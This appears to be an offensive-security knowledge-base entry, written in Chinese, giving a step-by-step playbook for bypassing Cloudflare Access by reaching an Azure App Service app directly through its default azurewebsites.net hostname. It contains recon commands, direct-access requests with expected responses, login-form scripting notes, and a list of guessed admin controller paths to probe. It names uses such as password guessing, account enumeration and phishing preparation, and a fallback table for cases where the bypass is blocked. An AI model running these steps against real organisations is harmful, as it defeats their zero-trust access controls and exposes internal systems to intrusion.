# Cloudflare Access 仅护业务域名 → Azure App Service 默认主机名绕过

## 1. 原理

组织通常这样部署：`colossus.example.com` / `order.example.com` / `support.example.com`（内部订单、对账单、客服后台）
挂在 Azure App Service 上，然后在 Cloudflare 给这些主机名套 **Cloudflare Access**（零信任 SSO，裸访问 403 或 302 到
`<team>.cloudflareaccess.com/cdn-cgi/access/login/<host>?kid=...`）。

问题在于：App Service 永远同时提供一个 Azure 分配的默认主机名

```
<app>.azurewebsites.net
```

DNS 直接解析到 Azure 边缘，**不经过 Cloudflare**，因此 Cloudflare Access 策略对它完全无效。
应用自身的认证层（ASP.NET MVC `[Authorize]` / 登录页 / 找回密码）就成了公网匿名可达的认证面。

比"证书反查源站 IP + Host 头覆盖"少两步：不用找 IP、不用伪造 Host/SNI，直接打默认域名即可。

## 2. 前置条件（缺一不可）

1. 业务主机名确实由 **Cloudflare Access** 保护（不是普通 CF 代理）。判据：403 + `server: cloudflare`，
   或 302 `Location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/...?kid=...`。
2. 应用托管在 Azure App Service。指纹（任一）：
   - `Server: Microsoft-IIS/10.0` + `X-AspNet-Version` / `X-AspNetMvc-Version`
   - `Set-Cookie: ARRAffinity=<64hex>; ARRAffinitySameSite=<64hex>`
   - `Set-Cookie: ASP.NET_SessionId=...`
   - CNAME 链指向 `*.azurewebsites.net` / `*.azurewebsites.windows.net` / `*.trafficmanager.net`
3. 应用**没有**启用 App Service Access Restrictions（IP 白名单）与 Easy Auth。
4. 全程零凭据；本机有系统代理时必须 `--noproxy '*'`。

## 3. 复现步骤

### 3.0 基线：确认门禁类型

```bash
curl -sk -o /dev/null -D - -w '%{http_code} %{size_download}\n' https://<BIZ_HOST>/
```

期望二选一：

```
HTTP/2 403
server: cloudflare
```

```
HTTP/2 302
location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/<BIZ_HOST>?kid=<hex>
```

### 3.1 定位默认主机名

```bash
# ① CNAME 链（最快，Azure 部署几乎必然泄露）
dig +short CNAME <BIZ_HOST>
dig +short <BIZ_HOST>

# ② 响应头里的 Azure/ARR 痕迹
curl -sI https://<BIZ_HOST>/ | grep -iE 'x-ms-|x-azure|arr|aspnet'

# ③ 页面/静态资源/重定向 URL、证书 SAN、Azure 默认错误页里抠 <app>
curl -s https://<BIZ_HOST>/ | grep -oE '[a-z0-9-]+\.azurewebsites\.net' | sort -u
```

`<app>` 一般就是项目名/环境名，也可能是 `app-<env>-<hash>`、`<brand>-<service>`。

### 3.2 直连默认域名

```bash
curl -sk --noproxy '*' -o login.html -D hdr.txt \
     -w '%{http_code} %{size_download}\n' https://<app>.azurewebsites.net/
```

命中判据（这就是"绕过成立"）：

```
HTTP/1.1 302 Found
Location: https://<app>.azurewebsites.net/Account/Login?ReturnUrl=%2F
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
X-AspNetMvc-Version: 5.2
Set-Cookie: ASP.NET_SessionId=...; path=/; HttpOnly
Set-Cookie: _culture=es; path=/
Set-Cookie: ARRAffinity=<hash>; path=/; HttpOnly; Secure; SameSite=None
Set-Cookie: ARRAffinitySameSite=<hash>; path=/; HttpOnly; SameSite=None
```

注意：302 指向的是**应用自己的** `/Account/Login`，不是 `cloudflareaccess.com` —— 这一步就已经绕过了 Access。

### 3.3 取完整登录表单

```bash
curl -sk --noproxy '*' -c jar.txt -o login.html -w '%{http_code} %{size_download}\n' \
     https://<app>.azurewebsites.net/Account/Login
grep -oE '<title>[^<]*</title>|<form action="[^"]*"|<input[^>]*name="[^"]*"' login.html
```

期望：

```
200 OK
Content-Length: 3963        # 各站不同，但应是完整模板而非 "Your app service is running"
<title><BRAND></title>
<form action="/Account/Login" method="post">
<input name="Email" ...> <input name="Password" type="password">
<input name="RememberMe" ...> <input name="__RequestVerificationToken" ...>
```

此时 `POST /Account/Login` 与 `POST /Account/ForgotPassword` 已可脚本化：
每次 POST 前必须重新 GET 一次登录页（`__RequestVerificationToken` 与 `ASP.NET_SessionId` 绑定）。

### 3.4 证明"同一实例 = 业务应用"，不是空占位页

三条独立证据，至少取两条：

1. **ARRAffinity 一致**：默认域名与业务域返回的 `ARRAffinity` 相同 ⇒ 同一 App Service 实例。
2. **模板一致**：`<title>`、favicon hash、`bundle.js`/`main.css` 的 sha256 与业务域一致。
3. **未授权控制器探针**（最硬的证据）：

```bash
curl -sk --noproxy '*' -o /dev/null -D - \
     https://<app>.azurewebsites.net/Clients/ClientsList
# 普通请求：302 Location: /Account/Login?ReturnUrl=%2FClients%2FClientsList

curl -sk --noproxy '*' -H 'X-Requested-With: XMLHttpRequest' -D - -o /dev/null \
     https://<app>.azurewebsites.net/Clients/ClientsList
# AJAX 请求：200 + X-Responded-JSON: {"status":401,"headers":{"location":"https://<app>.azurewebsites.net/Account/Login?ReturnUrl=%2FClients%2FClientsList"}}
```

`302 → /Account/Login` 而不是 404，说明路由存在且挂 `[Authorize]`，**只有认证层**在挡数据。
ASP.NET MVC 默认命名的控制器可批量试：
`/Clients/ClientsList`、`/UsersAdmin/UserAdminList`、`/Documents/Index`、`/Documents/IndexClient`、
`/Parameters/Index`、`/Bulletins/Index`、`/Orders/Index`、`/Statements/Index`。

## 4. 影响面

- 内部订单/客户对账单系统的**登录页与找回密码接口**对全网公开，绕过组织为内部系统配置的零信任门禁。
- 可匿名做：凭据强度验证（弱口令/默认口令）、登录接口限速与锁定策略测判定、邮箱存在性枚举、漏洞扫描、
  以及社工前置（真实登录页截图/钓鱼参数对齐）。
- Access 侧的日志与策略（MFA、设备姿态、地理围栏、审计）全部失效，流量打不到 CF 边缘。

## 5. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 默认域名 403 / 403.6 | App Service → Networking → Access Restrictions 只放 CF 回源段 | 找 staging slot / 其它未限制的 `*.azurewebsites.net` 实例 |
| 默认域名跳 `/.auth/login/aad` | 开了 Easy Auth（App Service Authentication） | 门禁未破，转别的入口 |
| 默认域名 NXDOMAIN / 404 | 默认主机名被删除或禁用 | 只能走 IP/Host 覆盖（见 kb id=1079 / 1048） |
| 看到 CF 拦截页 | 本机系统代理未关，流量回了 CF 边缘 | 全部命令加 `--noproxy '*'` |
| 200 但正文是 "Your web app is running" | 打到空占位站/另一 slot | 用 ARRAffinity + 模板 hash 比对排除 |
| 登录页 200 但 POST 401 无响应 | token 与 session 不配套 | 同一 `-b/-c jar` 先 GET 再 POST |

## 6. 相关条目

- kb id=1079：Cloudflare Access 仅边缘保护 + 源站 ALB IP + Host 头覆盖绕过
- kb id=1048：IP + Host 头绕过 Cloudflare 直连 SSO 门户
- kb id=94：证书 CN 反查源站 IP 的方法论

本条目是同一族的"零成本版本"：**先看 CNAME 有没有漏 `azurewebsites.net`，再考虑反查 IP**。